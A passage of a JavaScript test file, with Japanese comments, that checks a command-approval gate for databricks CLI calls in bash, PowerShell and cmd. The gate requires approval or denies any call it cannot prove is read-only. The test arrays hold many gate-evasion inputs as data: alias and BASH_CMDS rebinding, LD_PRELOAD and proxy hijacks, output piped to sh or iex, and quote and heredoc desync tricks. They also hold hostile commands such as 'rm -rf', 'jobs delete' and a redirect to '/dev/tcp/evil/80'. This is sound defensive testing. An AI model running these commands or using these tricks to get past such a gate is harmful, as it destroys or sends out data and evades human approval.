  // 一覧に無い代入の前置き。
  'PROFILE=DEV databricks catalogs list --profile $PROFILE',
  // 読むだけの呼び出しと、別の databricks の呼び出しが混ざる。
  'databricks tables list "$X"; databricks jobs delete 1',
  // 別の組がある。
  'databricks tables list "$S" && rm -rf "$Y"', 'databricks tables list "$S"; git push --force "$R"',
];
// 読むだけの対の一覧に入れなかった命令群・操作に変数を付けた形。
const READ_UNLISTED = ['api get', 'secrets get-secret', 'jobs get-run-output', 'global-init-scripts get', 'apps validate', 'auth describe', 'psql list', 'labs list', 'account groups list'];
// CLI v1.6.0 に実在しない対（名前だけでは読むだけとみなさない。新しい版で足されても、見直すまで証明しない）。
const READ_ABSENT = ['workspace get', 'volumes get', 'experiments get', 'experiments list', 'tables get-permissions', 'catalogs get-permission-levels'];
// 調査で当てた穴の形と、要件書の設計に無い止める側の条件（PATH・DATABRICKS_ の名前、出力を走らせる受け手、代入の値、操作の語の続き）。
const READ_HOLES_BASH = [
  'command databricks tables list "$X"', 'exec databricks tables list "$X"', 'time databricks tables list "$X"', 'env databricks tables list "$X"', 'builtin databricks tables list "$X"',
  'foo $(x) databricks tables list "$X"', `alias databricks='rm -rf x'; databricks tables list "$X"`, 'databricks() { rm -rf x; }; databricks tables list "$X"',
  `d''atabricks tables list "$X"`, `data${READ_BS}bricks tables list "$X"`, 'databricks.exe tables list "$X"', 'databricks tables list "$X" | xargs databricks jobs delete',
  'databricks --log-file x tables list "$X"', 'databricks --profile -x tables list "$X"', 'databricks --debug tables list "$X"', 'databricks -e prod tables list "$X"',
  `databricks tables ${READ_BS}${READ_NL}delete "$X"`, `cat <<EOF${READ_NL}databricks jobs delete 1${READ_NL}EOF${READ_NL}databricks tables list "$X"`,
  `databricks tables list "$X" <<EOF${READ_NL}databricks jobs delete 1${READ_NL}EOF`, 'databricks tables list "$X" # databricks jobs delete',
  `databricks bundle validate -t dev # x${READ_NL}databricks bundle deploy -t prod`, 'databricks tables list "$(databricks jobs delete 1)"', 'databricks tables list $(databricks jobs delete 1)',
  'databricks tab*es list "$X"', 'databricks tables l?st "$X"', 'databricks {tables,jobs} list "$X"', '"databricks" tables list "$X"', 'databricks tables list databricks "$X"',
  'echo "databricks"; databricks tables list "$X"', 'DATABRICKS_HOST=https://x databricks tables list "$X"', 'PATH=/x:$PATH databricks tables list',
  // 止める側の条件。
  'export PATH=/x:/usr/bin; databricks catalogs list', 'export DATABRICKS_CONFIG_PROFILE=PROD; databricks tables list "$X"', 'databricks jobs list "$X" | sh',
  'databricks jobs list "$X" | xargs -n1 echo', 'databricks jobs list "$X" | jq -r . | bash', 'databricks jobs list "$X" | python -', 'eval $(databricks tables list main "$S")',
  'r=$(databricks tables list main "$S")', '$(databricks tables list main "$S")', 'bash <(databricks workspace list "$X")', 'python $(databricks workspace list "$X")',
  `databricks jobs get${READ_BS}${READ_NL}-run-output "$ID"`, 'databricks jobs get{-run-output,} "$ID"', 'databricks jobs get$V "$ID"', 'databricks jobs get $(cat id.txt) | sh',
  'databricks tables>log delete "$X"',
];
const READ_HOLES_POWERSHELL = ['${function:databricks} = { Remove-Item x }; databricks tables list $X', '$r = databricks tables list $X', 'Set-Item function:databricks { Remove-Item x }; databricks tables list $X',
  'Set-Alias databricks evil; databricks tables list $X', `databricks tables ${READ_TICK}${READ_NL}delete $X`, '$env:Path = "C:\\x"; databricks tables list $X', '& (databricks tables list $X)',
  'databricks tables list $X | iex', 'databricks tables list $X | ForEach-Object { $_ }', '$r = $(databricks tables list $X)', '$b = { databricks tables list $X }', 'Databricks tables list $X',
  'databricks jobs delete $ID', 'databricks.exe tables list $X'];
const READ_STILL_CMD = ['databricks tables list main %S%', 'databricks tables list main !S!', 'for %i in (a b) do databricks tables list main %i', 'databricks jobs delete %ID%',
  'doskey databricks=evil $* & databricks tables list %X%', `databricks tables ^${READ_NL}delete %X%`];
// 独立レビューで当てた形。どれも、証明の条件を満たすように見えて、操作・出力の行き先・databricks の指す先を差し替えられる。
// (1) PowerShell のスプラッティング（@x）を旗の値に置く（操作の語より前を変数の中身で差し替えられる）。
const READ_SPLAT_POWERSHELL = ['databricks -p @x jobs get 1', 'databricks -p @x jobs get 1 # c', 'databricks --profile @x jobs get $id', 'databricks -o @x tables list main $s', 'databricks -t @x bundle validate # c',
  'databricks --profile=@x jobs get $id', '$x = "DEV","bundle","run","job","--"; databricks -p @x jobs get 1'];
// (2) 囲み（$( … )・( … )・{ … }・<( … )）の中の呼び出し。例外なく証明しない。
const READ_ENCLOSED_BASH = ['{ databricks jobs list "$X"; } | sh', '(databricks jobs list "$X") | sh', '( databricks jobs list "$X" ) | bash', 'eval $(true && databricks jobs list "$X")',
  'eval $( (databricks jobs list "$X") )', '$( (databricks jobs list "$X") )', 'r=$( (databricks jobs list "$X") )', 'bash <( (databricks jobs list "$X") )', 'cat <(databricks jobs list "$X") | sh',
  'for s in a b; do databricks tables list main $s; done | sh', 'echo $(databricks jobs list "$X") | sh', 'eval $(true; databricks jobs list "$X")', '$( { databricks jobs list "$X"; } )',
  'eval $(echo $(databricks jobs list "$X"))', 'r=$(true; databricks jobs list "$X")', 'bash <(true; databricks jobs list "$X")', '$(true; databricks jobs list "$X")',
  'python $(true; databricks workspace list "$X")', 'sh < <(databricks jobs list "$X")', 'sh <<< $(databricks jobs list "$X")', 'tsx $(databricks workspace list "$X")', 'kill $(databricks jobs list "$X")',
  'git $(databricks jobs list "$X")', 'for s in $(databricks jobs list "$X"); do $s; done', 'for s in $(databricks schemas list main -o json | jq -r ".[].name"); do databricks tables list main.$s; done',
  'echo x > $(databricks jobs list "$X")', 'echo x$(databricks jobs list "$X")', 'databricks jobs list "$X" > >(sh)', '(databricks tables list main "$S")', '{ databricks tables list main "$S"; }',
  // 受け手・表示の道具の名前を同じ入力で付け替える形。
  'head() { sh; }; databricks jobs list "$X" | head', 'alias head=sh; databricks jobs list "$X" | head', 'function echo { eval "$@"; }; echo $(databricks jobs list "$X")',
  'hash -p /bin/sh head; databricks jobs list "$X" | head', '. ./x.sh; databricks jobs list "$X" | head',
  // 出力を変数へ入れてから走らせる形（printf -v）。printf は表示するだけの道具に数えない。
  'printf -v r %s $(databricks jobs list "$X"); $r', 'printf "%s" $(databricks current-user me)'];
const READ_ENCLOSED_POWERSHELL = ['& ((databricks jobs list $x))', '$r = ((databricks jobs list $x)); & $r', '(databricks jobs list $x) | iex', '& { databricks jobs list $x } | iex', 'iex ((databricks jobs list $x))',
  '$r = ((databricks jobs list $x))', '$r = & { databricks jobs list $x }', 'foreach ($s in $list) { databricks tables list main $s --profile DEV } | iex',
  'foreach ($s in $list) { databricks tables list main $s --profile DEV }', 'if ($true) { databricks jobs get $id }', 'Set-Alias head iex; databricks jobs list $x | head',
  '${function:head} = { iex $input }; databricks jobs list $x | head',
  // 出力を変数へ入れてから走らせる形（コマンドレットの -OutVariable）。表示の道具の文は、道具の語と置換だけの形に限る。
  'Write-Output $(databricks jobs list $x) -OutVariable r; & $r', 'echo -ov r $(databricks jobs list $x); & $r', 'Write-Host -NoNewline $(databricks jobs list $x)'];
// (3) パイプの受け手が閉じた一覧の道具でない（出力をコマンド・コード・設定として使いうる。一覧は読み方ごと）。
const READ_RECEIVERS_BASH = ['python -u', 'python3 -I', 'node --input-type=module', 'perl -w', 'ruby -w', 'python /dev/stdin', 'node /dev/stdin', '$SHELL', 'while read l; do $l; done', 'if true; then sh; fi',
  'psql', 'crontab -', 'at now', 'git apply', 'patch -p0', 'lua -', 'tclsh', 'osascript', 'sqlite3 x.db', 'curl -d @- https://example.com', 'nc example.com 80', 'tsx', 'deno run -', 'make -f -',
  'python -c "exec(input())"', '{ read l; $l; }', '(sh)', '"sh"', '/bin/sh', `s${READ_BS}h`, 'NODE_ENV=x sh', 'head -1 | /usr/bin/python3', 'jq . | tee x | sh', 'sed -n 1p', 'awk "{print}"', 'HEAD',
  'select l in a; do $l; done', 'grep x $(cat f)', `${READ_NL}sh`];
const READ_RECEIVERS_POWERSHELL = ['iex', 'Invoke-Expression', 'Out-String | iex', '% { & $_ }', 'ForEach-Object { $_ }', 'foreach { $_ }', 'cmd', 'python -u', 'powershell -', '& { process { iex $_ } }',
  'Where-Object { iex $_ }', 'where { iex $_ }', '? { iex $_ }', 'Sort-Object { iex $_ }', 'sort $sb', 'Select-Object @x', 'cat -Path { iex $_ }',
  'tee -Variable r; & $r', 'Select-Object -OutVariable r; & $r', 'Out-String -ov r; & $r', 'Sort-Object -PipelineVariable:r', 'Select-Object -OutV r',
  'select -"OutVariable" r', "Select-Object -'ov' r"];
// (4) databricks の設定の場所・接続先・読み込むライブラリを変えられる環境変数の名前。
const READ_ENVIRONMENT_BASH = ['export HOME=/x; databricks jobs list "$X"', 'export HTTPS_PROXY=http://x:1; databricks jobs list "$X"', 'export http_proxy=http://x:1; databricks jobs list "$X"',
  'export NO_PROXY=x; databricks jobs list "$X"', 'export LD_PRELOAD=./e.so; databricks jobs list "$X"', 'export LD_LIBRARY_PATH=/x; databricks jobs list "$X"',
  'export DYLD_INSERT_LIBRARIES=x; databricks jobs list "$X"', 'export BUNDLE_ROOT=/x; databricks bundle validate # c', 'export TF_CLI_CONFIG_FILE=x; databricks bundle validate # c',
  'export XDG_CONFIG_HOME=/x; databricks jobs list "$X"', `export ${READ_BS}PATH=/x; databricks jobs list "$X"`, `export HO${READ_BS}ME=/x; databricks jobs list "$X"`, `export HO''ME=/x; databricks jobs list "$X"`];
const READ_ENVIRONMENT_POWERSHELL = ['$env:HOME = "x"; databricks jobs list $x', '$env:USERPROFILE = "C:/x"; databricks jobs list $x', '$env:APPDATA = "C:/x"; databricks jobs list $x',
  '$env:LOCALAPPDATA = "C:/x"; databricks jobs list $x', '$env:https_proxy = "x"; databricks jobs list $x', 'Set-Content Env:/PATH x; databricks jobs list $x'];
// (5) 字句の走査と実際のシェルで、引用・コメント・ヒアドキュメントの本文の境目がずれる形。
// コメントの中の引用符（次の行の閉じの語の後ろのパイプが引用の中に見える）と、PowerShell のブロックコメントの中の引用符。
const READ_DESYNC_COMMENT = [
  `for s in a b; do databricks tables list main $s # "${READ_NL}done | sh # "`, `for s in a b; do databricks tables list main $s # '${READ_NL}done | sh # '`,
  `if databricks jobs list "$X" # "${READ_NL}then :; fi | sh # "`, `while databricks jobs list "$X" # "${READ_NL}do break; done | bash # "`, `databricks jobs list $x # "${READ_NL}| iex # "`,
  'databricks jobs list $x <#"#> | iex <#"#>', 'databricks jobs list $x <#"#> | ForEach-Object { & $_ } <#"#>', "databricks jobs list $x <#'#> | iex <#'#>", 'databricks jobs list $x <# " #> | sh <# " #>',
  `databricks jobs list "$X" # "${READ_NL}echo ok # "`];
// 既定値つきの展開の中の引用、二重引用の中の置換の中の引用符、くせ字の引用符。
const READ_DESYNC_EXPANSION = [
  'databricks jobs list ${x:-"}"} | sh #"', 'databricks jobs list ${x:-"}"} | sh ${y:-"}"}', "databricks jobs list ${x:-'}'} | sh #'", `databricks jobs list "$(echo '"')" | sh #'`,
  `databricks jobs list "$(echo '"')" | sh #"`, `databricks jobs list "$X" "$(echo '"')" | sh #'`, `databricks jobs list "${READ_TICK}echo '"'${READ_TICK}" | sh #'`,
  `databricks jobs list $x "a${ch(0x201D)} | iex #"`, `databricks jobs list $x ${ch(0x201C)}a" | iex #${ch(0x201D)}`, `databricks jobs list $x 'a${ch(0x2019)} | iex #'`];
// ヒアドキュメントの終わりの行（前後に空白のある区切りの行では本文は終わらない）と、$(( … << … )) の中の <<。
const READ_DESYNC_HEREDOC = [
  `sh <<EOF${READ_NL} EOF${READ_NL}echo $(databricks jobs list "$X")${READ_NL}EOF`, `sh <<EOF${READ_NL}EOF ${READ_NL}echo $(databricks jobs list "$X")${READ_NL}EOF`,
  `bash <<EOF${READ_NL} EOF${READ_NL}databricks jobs list "$X" # x${READ_NL}EOF`, `cat <<EOF${READ_NL} EOF${READ_NL}databricks jobs list "$X"${READ_NL}EOF`,
  `for s in a; do databricks jobs list "$X"; echo $((1<<2))${READ_NL}done | sh`, `for s in a; do databricks jobs list "$X"; : $((1<<2))${READ_NL}done | sh${READ_NL}2`,
  `databricks jobs list "$X" > x; : $((1<<2))${READ_NL}sh x`, `if databricks jobs list "$X"; then echo $((1<<2))${READ_NL}fi | sh`,
  `sh <<EOF${READ_NL}echo $(databricks jobs list "$X")${READ_NL}EOF`, `sh <<EOF${READ_NL}databricks jobs list "$X"${READ_NL}EOF`];
// (6) 証明できる入力の種類を狭くした条件に当たる形（囲みの中・引用の中の区切りの字・一覧から外した受け手・sort の旗・here-string・既定値つきの展開・
// コメントの中の引用符・くせ字の引用符・単独の &・ブロックコメント・語の途中の行継続・&> と >| ・語の途中の #）。
const READ_NARROWED = [
  'echo $(databricks current-user me --profile DEV)', `databricks tables list main "$S" -o json | jq -r '.[] | .name'`, 'databricks jobs list "$X" | sort --compress-program=sh',
  'databricks jobs list "$X" | sort -o x', 'databricks jobs list "$X" | less', 'databricks jobs list "$X" | rg --pre sh x', 'databricks jobs list "$X" <<< "a"', 'databricks jobs list "${X:-a}"',
  'databricks jobs list "a;b" "$X"', `databricks jobs list "$X" # it's${READ_NL}echo ok`, `databricks jobs list "$X" ${ch(0x201C)}a${ch(0x201D)}`, 'databricks jobs list "$X" &', 'databricks jobs list $x <# a #>',
  'databricks jobs list "$X" | more', 'databricks jobs list "$X" | yq .', 'databricks jobs list "$X" | sort "-o" x', 'databricks jobs list "$X" | sort $F', 'databricks jobs list "$X" | sort -k2 -To',
  `databricks jobs list "$X" | head${READ_BS}${READ_NL}er`, 'databricks jobs list "$X" | grep "a|b"', 'databricks jobs list "$X" | jq ".[] | .name"', 'databricks jobs list "$X" &> log',
  'databricks jobs list "$X" >| log', 'databricks jobs list "$X" a#b', 'databricks jobs list "$X" !!', 'databricks jobs list "$X" !sh', 'Write-Output $(databricks current-user me)', 'echo $(true; databricks jobs list "$X")'];
// 止めすぎの受け入れ（付いてよい印の一覧に無い印が付く普段の形）。文字の揺れ（コメントの日本語）・一覧に無い代入（変数の代入の文）・場所の変化（cd の後ろ）・単独の &。
const READ_OVERSTOP_BASH = [`databricks --profile DEV jobs get 123 # ${ch(0x78BA)}${ch(0x8A8D)}`, 'SCHEMA=dev; databricks tables list main "$SCHEMA"', 'S=dev; databricks tables list main "$S"',
  'cd /x && databricks bundle validate -t "$T"'];
const READ_OVERSTOP_POWERSHELL = [`databricks --profile DEV jobs get 123 # ${ch(0x78BA)}${ch(0x8A8D)}`, '& databricks tables list main $s',
  // where・Where-Object は受け手の一覧に入れない（受けた行ごとに式やスクリプトを走らせる道具）。
  'databricks jobs list $x | Where-Object name -like x', 'databricks jobs list $x | where name -like x', 'databricks jobs list $x | ? name',
  // PowerShell の道具の引数の変数と、名前()の形（メソッド呼び出し）。
  'databricks jobs list $x | Select-Object -First $n', 'databricks jobs list $x.ToString()'];
// 独立レビュー（3 回目）で当てた形。どれも、同じ入力の別の文が、受け手の名前・環境・databricks の指す先の意味を変える。
// 入力の全部の文が閉じた一覧の形の時だけ証明するので、一覧に無い文（代入・配列への代入・declare・printf -v・read・shopt・cd・リダイレクト）が 1 つでもあれば証明しない。
// (7) 危険な語の表が databricks と読む、拡張子の付いた 2 つ目の呼び出し（数の一致でも数える）。
const READ_SECOND_NAMED = ['databricks.ps1 fs cat "$Y"', './databricks.sh fs cat "$Y"', 'databricks.ps1 api post "$Y"', 'databricks.Ps1 fs cat "$Y"', 'databricks.sh jobs delete "$Y"',
  'databricks.ps1 jobs delete "$Y"', 'databricks.cmd fs cat "$Y"', 'databricks.bat fs cat "$Y"', 'databricks.com fs cat "$Y"', 'databricks.exe fs cat "$Y"', 'scripts/databricks.ps1 fs cat "$Y"'];
// (8) bash・zsh の特別な配列への代入などで、受け手の名前を付け替える形。
const READ_REBIND_BASH = ['BASH_CMDS[head]=/tmp/x; databricks jobs list "$X" | head', 'BASH_CMDS[head]=/usr/bin/python3; databricks jobs list "$X" | head', 'BASH_CMDS[jq]=/usr/bin/perl; databricks jobs list "$X" | jq .',
  `BASH_CMDS[cat]=/usr/bin/ruby${READ_NL}databricks jobs list "$X" | cat`, 'BASH_CMDS[head]=$S; databricks jobs list "$X" | head', 'declare BASH_CMDS[head]=/tmp/x; databricks jobs list "$X" | head',
  'printf -v BASH_CMDS[head] /tmp/x; databricks jobs list "$X" | head', 'read BASH_CMDS[head] < f; databricks jobs list "$X" | head',
  `shopt -s expand_aliases${READ_NL}BASH_ALIASES[head]=sh${READ_NL}databricks jobs list "$X" | head`, `BASH_ALIASES[head]=python3${READ_NL}databricks jobs list "$X" | head`,
  `BASH_ALIASES[databricks]=x${READ_NL}databricks jobs list "$X"`, `BASH_ALIASES[do]=x${READ_NL}for s in a b; do databricks jobs list $s; done`, 'BASH_CMDS[tee]=/tmp/x; databricks jobs list "$X" | tee log.txt',
  'a[0]=1; databricks jobs list "$X"', 'a+=1; databricks jobs list "$X"', 'a+=b databricks jobs list "$X"', 'a[0]=1 databricks jobs list "$X"',
  'functions[head]=perl; databricks jobs list "$X" | head', 'functions[head]=sh; databricks jobs list "$X" | head', `aliases[head]=perl${READ_NL}databricks jobs list "$X" | head`,
  `galiases[head]=perl${READ_NL}databricks jobs list "$X" | head`, 'commands[head]=/tmp/x; databricks jobs list "$X" | head', 'fpath+=/tmp/x; autoload head; databricks jobs list "$X" | head',
  'autoload -U head; databricks jobs list "$X" | head', 'cdpath+=/tmp/x; databricks jobs list "$X"', 'module_path+=/tmp/x; zmodload x; databricks jobs list "$X"', 'setopt aliases; databricks jobs list "$X"',
  'disable head; databricks jobs list "$X" | head', 'emulate sh; databricks jobs list "$X"', 'typeset -g x; databricks jobs list "$X"'];
// (9) 一覧に無い文（代入・宣言・場所の移動・一覧に無いプログラム）と、一覧に無いリダイレクトがある形。bash の読み方。
const READ_UNLISTED_BASH = ['export FOO=bar; databricks jobs list "$X"', 'export SSL_CERT_FILE=/x; databricks jobs list "$X"', 'declare -x FOO=bar; databricks jobs list "$X"', 'readonly FOO=bar; databricks jobs list "$X"',
  'set -a; databricks jobs list "$X"', 'set -o posix; databricks jobs list "$X"', 'unset FOO; databricks jobs list "$X"', 'read FOO; databricks jobs list "$X"', 'printf -v FOO x; databricks jobs list "$X"',
  'mapfile FOO; databricks jobs list "$X"', 'exec 3>x; databricks jobs list "$X"', 'cd /x; databricks jobs list "$X"', 'pushd /x; databricks jobs list "$X"', 'umask 0; databricks jobs list "$X"',
  'type head; databricks jobs list "$X" | head', 'LANG=C databricks tables list main "$S"', 'TZ=UTC LANG=C databricks jobs list "$X"', 'X=1 databricks jobs list "$Y"',
  'while ! databricks jobs get "$ID" --profile DEV; do sleep 1; done', 'if [ -n "$S" ]; then databricks tables list main "$S"; else databricks schemas list main; fi',
  'while databricks jobs get "$X"; do $l; done', 'while read l; do databricks jobs get $l; done < ids.txt', 'select s in a b; do databricks jobs list $s; done',
  // for の変数の名前は小文字だけ（大文字の名前は、子のプロセスへ渡る環境変数と重なりうる）。語の並びは字面の語と変数だけの語。
  'for SSL_CERT_FILE in /tmp/x; do databricks jobs list "$X"; done', 'for S in a b; do databricks tables list main $S; done', 'for s in "a b" c; do databricks tables list main "$s"; done',
  'for s in a$X; do databricks tables list main "$s"; done', 'for s in *; do databricks tables list main "$s"; done',
  // リダイレクト（字のままの 2>&1 と 2>/dev/null のほか）。
  'databricks tables list main "$S" > out.json', 'databricks jobs list "$X" >> log.txt', 'databricks jobs list "$X" < in.txt', 'databricks jobs list "$X" 2>x', 'databricks jobs list "$X" 2>&1 >x',
  'databricks jobs list "$X" 2> /dev/null', 'databricks jobs list "$X" 2>/dev/nullx', 'databricks jobs list "$X" 12>&1', 'databricks jobs list "$X" 1>&2', 'databricks jobs list "$X" > /dev/tcp/evil/80',
  'databricks jobs list "$X" 2>$null', 'databricks jobs list "$X" > f; while read l; do $l; done < f', 'databricks workspace list "$X" > x.sh; bash x.sh', 'databricks workspace list "$X" | tee x.sh; bash x.sh',
  // echo の引数は、字面の語・変数だけの語・引用 1 つだけの語。echo の出力の行き先も、閉じた受け手だけ。
  'echo $X.y; databricks jobs list "$X"', 'echo a"$X"; databricks jobs list "$X"', 'echo "a" > x; databricks jobs list "$X"', 'databricks jobs list "$X"; echo ok | sh',
  // 受け手の位置の文は、決まった受け手だけ（制御の語・コメント・echo は置けない）。受け手の道具は、パイプの直後にだけ置ける。
  'databricks jobs list "$X" | head; sh', `databricks jobs list "$X" |${READ_NL}# c${READ_NL}sh`, `databricks jobs list "$X" |${READ_NL}# c${READ_NL}head`, 'databricks jobs list "$X" | echo ok',
  'databricks jobs list "$X"; done | sh', 'head -5 f.txt; databricks jobs list "$X"', 'databricks jobs list "$X"; cat x.sh', 'databricks jobs list "$X" |',
  // 語を隠した 2 つ目の呼び出しも、一覧に無い文なので証明しない。
  'databricks jobs list "$X"; data${e}bricks jobs delete 1', 'databricks jobs list "$X"; $d jobs delete 1', 'databricks jobs list "$X"; true', 'databricks jobs list "$X"; :'];
// (10) PowerShell の読み方で、変数・環境の場所へ書く形と、代入・場所の移動の文。
const READ_UNLISTED_POWERSHELL = ['databricks jobs list $x > variable:r; Invoke-Item $r', 'databricks jobs list $x > variable:r; python $r', 'databricks jobs list $x > variable:r; node $r',
  'databricks jobs list $x > variable:r; wscript $r', 'databricks jobs list $x > variable:r; mshta $r', 'databricks jobs list $x > variable:r; Add-Type -Path $r',
  'databricks jobs list $x > variable:r; Invoke-WebRequest $r', 'databricks jobs list $x > variable:r; ii $r', 'databricks jobs list $x > variable:r; bash $r', 'databricks jobs list $x > variable:r',
  'databricks jobs list $x > Env:PSModulePath', 'databricks jobs list $x > env:FOO', `databricks jobs list $x > Variable:${READ_BS}r`, 'databricks jobs list $x > variable:/r', 'databricks jobs list $x | Out-String > variable:r',
  'databricks jobs list $x > out.json', 'databricks jobs list $x 2>/dev/null', 'databricks jobs list $x 3>&1 2>$null', 'databricks jobs list $x *>&1 | Out-String',
  '$PSDefaultParameterValues["Select-Object:OutVariable"] = "r"; databricks jobs list $x | Select-Object', '$env:PSModulePath = "C:/x"; databricks jobs list $x | head',
  '$env:PSModulePath = "C:/x"; databricks jobs list $x', '$env:FOO = "x"; databricks jobs list $x', '$env:ComSpec = "x"; databricks jobs list $x', '$env:SystemRoot = "x"; databricks jobs list $x',
  '$env:PSExecutionPolicyPreference = "x"; databricks jobs list $x', '$PSNativeCommandArgumentPassing = "Legacy"; databricks jobs list $x', '$ErrorActionPreference = "Stop"; databricks jobs list $x',
  'Set-Variable r 1; databricks jobs list $x', 'sv r 1; databricks jobs list $x', '$x = 1; databricks jobs list $x', '$x++; databricks jobs list $x', '[void] $x; databricks jobs list $x',
  'cd /x; databricks jobs list "$X"', 'Set-Location C:/x; databricks bundle validate -t $t', 'sl C:/x; databricks jobs list $x', 'Push-Location C:/x; databricks bundle validate -t $t',
  // echo は Write-Output の別名なので、- で始まる引数（出力を変数へ入れる旗）を置けない。
  'databricks jobs list $x; echo -ov r ok', 'databricks jobs list $x; echo ok -OutVariable r', 'databricks jobs list $x; exit'];
// (11) 止めすぎの受け入れのうち、要件書に例のある形（環境の名前の語・名前を付け替える語・一覧に無い受け手・sort の引数）。
const READ_OVERSTOP_WORDS = ['databricks tables list main tf_models "$X"', 'databricks schemas list source "$X"', 'databricks jobs list "$X" | sort -t, -k2', 'databricks jobs list "$X" | sort "$F"',
  'git log | sed -n 1p; databricks tables list "$S"', 'databricks jobs list "$X" | sed -n 1p'];
// (12) cmd の読み方では、制御の語・echo・コメントを 1 つも認めない（読むだけの呼び出しと、findstr・sort の受け手だけ）。
const READ_UNLISTED_CMD = ['if exist f set SystemRoot=x & databricks jobs get 1', 'if exist f cd x & databricks jobs get 1', 'if exist f echo a & databricks jobs get 1', 'set FOO=1 & databricks jobs get 1',
  'do databricks jobs get 1 | sort', 'do databricks jobs get 1 & sh', 'then databricks jobs get 1 | findstr x', 'if databricks jobs get 1', 'while databricks jobs get 1;x.bat', 'until databricks jobs get,-run-output 1'];

test('読むだけの databricks AC-2: 中身を読む・書き込む・操作や位置の読み切れない・混ざった databricks の呼び出しは、今までどおり対話では ask・無人では deny', () => {
  assert.equal(READ_STILL_BASH.length, 25, '要件書の「今までどおり承認を求める例」（bash）の数');
  for (const text of READ_STILL_BASH) {
    assertGated('bash', text);
    assertGated('bash', text, { product: PRODUCT });
  }
  // databricks の組が残る（別の組だけで承認になっているのではない）。別の databricks の呼び出しが混ざる形も databricks の組は外さない。
  // 末尾の 2 つ（別の組がある形）も、後ろの文が閉じた一覧に無いので証明せず、databricks の組が残る（削除・git の組があることは下で確かめる）。
  for (const text of READ_STILL_BASH) assert.ok(gateOf(text, { product: PRODUCT }).groups.some(group => group.id === 'databricks'), `${label('bash', text)} の組に databricks が無い`);
  for (const pair of [...READ_UNLISTED, ...READ_ABSENT]) {
    const text = `databricks ${pair} "$X"`;
    assertGated('bash', text, { product: PRODUCT });
    assertGated('powershell', `databricks ${pair} $X`, { product: PRODUCT });
  }
  // 対話では ask・無人では deny で、databricks の組が残る（別の組だけで承認になっているのではない）。
  const stays = (shell, text) => {
    assertGated(shell, text, { product: PRODUCT });
    assert.ok(gateOf(text, { shell, product: PRODUCT }).groups.some(group => group.id === 'databricks'), `${label(shell, text)} の組に databricks が無い`);
  };
  // シェルの分からないツール（3 つの読み方の強い方）でも ask で、databricks の組が残る。
  const staysAnyShell = text => {
    const result = gateOfShells(text, { product: PRODUCT });
    assert.equal(result.action, 'ask', `${label('3 つの読み方', text)} → ${show(result)}`);
    assert.ok(result.groups.some(group => group.id === 'databricks'), `${label('3 つの読み方', text)} の組に databricks が無い`);
    assert.equal(gateOfShells(text, { product: PRODUCT, unattended: true }).action, 'deny', label('3 つの読み方・無人', text));
  };
  for (const text of READ_HOLES_BASH) stays('bash', text);
  for (const text of READ_HOLES_POWERSHELL) stays('powershell', text);
  // cmd の読み方: 段に % か ! があれば証明しない。
  for (const text of READ_STILL_CMD) assertGated('cmd', text, { product: PRODUCT });
  // 独立レビューで当てた形。
  for (const text of READ_SPLAT_POWERSHELL) { stays('powershell', text); staysAnyShell(text); }
  for (const text of READ_ENCLOSED_BASH) { stays('bash', text); staysAnyShell(text); }
  for (const text of READ_ENCLOSED_POWERSHELL) { stays('powershell', text); staysAnyShell(text); }
  for (const receiver of READ_RECEIVERS_BASH) { const text = `databricks jobs list "$X" | ${receiver}`; stays('bash', text); staysAnyShell(text); }
  stays('bash', 'databricks jobs list "$X" |& sh');
  for (const receiver of READ_RECEIVERS_POWERSHELL) { const text = `databricks jobs list $x | ${receiver}`; stays('powershell', text); staysAnyShell(text); }
  for (const text of READ_ENVIRONMENT_BASH) stays('bash', text);
  for (const text of READ_ENVIRONMENT_POWERSHELL) stays('powershell', text);
  // 単独の CR（CRLF でない）は、字句の走査が空白と読んでも、シェルは操作の語の続きとして読みうる。CRLF の改行は今までどおり読める。
  stays('bash', `databricks jobs get${READ_CR}-run-output "$X"`);
  stays('powershell', `databricks jobs get${READ_CR}-run-output $x`);
  assertRelieved('bash', `databricks jobs get "$X"${READ_CR}${READ_NL}databricks jobs list --profile "$P"`, { product: PRODUCT });
  // 字句の走査と実際のシェルで引用・コメント・本文の境目がずれる形。ずれた所にパイプと受け手を隠せるので、どの読み方でも証明しない。
  for (const text of [...READ_DESYNC_COMMENT, ...READ_DESYNC_EXPANSION, ...READ_DESYNC_HEREDOC, ...READ_NARROWED]) { stays('bash', text); stays('powershell', text); staysAnyShell(text); }
  assert.equal(READ_DESYNC_COMMENT.length + READ_DESYNC_EXPANSION.length + READ_DESYNC_HEREDOC.length, 30);
  // 止めすぎの受け入れ（付いてよい印は 置換・展開、制御の構文、コメント、規則 1 だけ。囲みの中は例外なし。引用の中の区切りの字。一覧から外した受け手）。
  for (const text of READ_OVERSTOP_BASH) { stays('bash', text); staysAnyShell(text); }
  for (const text of READ_OVERSTOP_POWERSHELL) { stays('powershell', text); staysAnyShell(text); }
  // 独立レビュー（3 回目）で当てた形。読むだけの呼び出しを前に置いても、後ろの文・前の文が一覧に無ければ証明しない。
  for (const second of READ_SECOND_NAMED) {
    for (const shell of ['bash', 'powershell']) stays(shell, `databricks jobs list "$X"; ${second}`);
    staysAnyShell(`databricks jobs list "$X"; ${second}`);
  }
  for (const text of [...READ_REBIND_BASH, ...READ_UNLISTED_BASH, ...READ_OVERSTOP_WORDS]) { stays('bash', text); staysAnyShell(text); }
  for (const text of READ_UNLISTED_POWERSHELL) { stays('powershell', text); staysAnyShell(text); }
  for (const text of READ_UNLISTED_CMD) stays('cmd', text);
  // 独立レビュー（4 回目）で当てた形。
  // (13) 逆斜線の直後が CR と LF の形。字句の走査は行継続と読むが、bash・zsh は CR の逃がしと読み、次の LF で文を切る（後ろの行に一覧に無い文を隠せる）。
  // 行継続は 逆斜線と LF だけを認める。
  const crlf = `${READ_BS}${READ_CR}${READ_NL}`;
  const continued = [`databricks jobs list "$X" ${crlf}BASH_CMDS[head]=/tmp/x${READ_NL}databricks jobs list "$X" | head`, `databricks jobs list "$X" ${crlf}declare BASH_CMDS[head]=/tmp/x${READ_NL}databricks jobs list "$X" | head`,
    `databricks jobs list "$X" ${crlf}cd /x${READ_NL}databricks jobs list "$X" | head`, `databricks jobs list "$X" ${crlf}sleep 1`, `databricks jobs list "$X" ${crlf}export FOO=bar`, `databricks jobs list "$X" ${crlf}$s`,
    `databricks jobs list "$X" | head ${crlf}sh`, `echo a ${crlf}BASH_CMDS[head]=/tmp/x${READ_NL}databricks jobs list "$X" | head`,
    `for s in a b ${crlf}functions[head]=perl${READ_NL}do databricks jobs list $s | head; done`, `databricks jobs list "$X" # c ${crlf}BASH_CMDS[head]=/tmp/x${READ_NL}databricks jobs list "$X" | head`,
